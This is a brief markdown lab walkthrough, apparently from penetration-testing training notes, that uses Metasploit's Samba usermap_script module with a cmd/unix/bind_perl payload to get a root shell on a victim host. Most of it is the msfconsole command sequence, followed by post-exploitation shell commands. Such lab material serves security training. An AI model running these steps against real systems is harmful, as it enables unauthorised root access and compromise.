# Samba usermap remote command execution

## Pre requisites
[Metasploit](metasploit)
## Intro
This exploits a vulnerability that runs before the user gets authenticated and allows arbitrary command execution giving us a root shell.

## Activity

    services -S samba
    search samba
    use exploit/multi/samba/usermap_script
    info
    set RHOST LINUX_VICTIM_IP
    show payloads
    set payload cmd/unix/bind_perl
    exploit

try some bash commands `whoami`,`pwd`,`ls`

ctrl z to make it a background session

## Extensions
[Meterpreter Shell Upgrade](meterpreter-shell-upgrade)
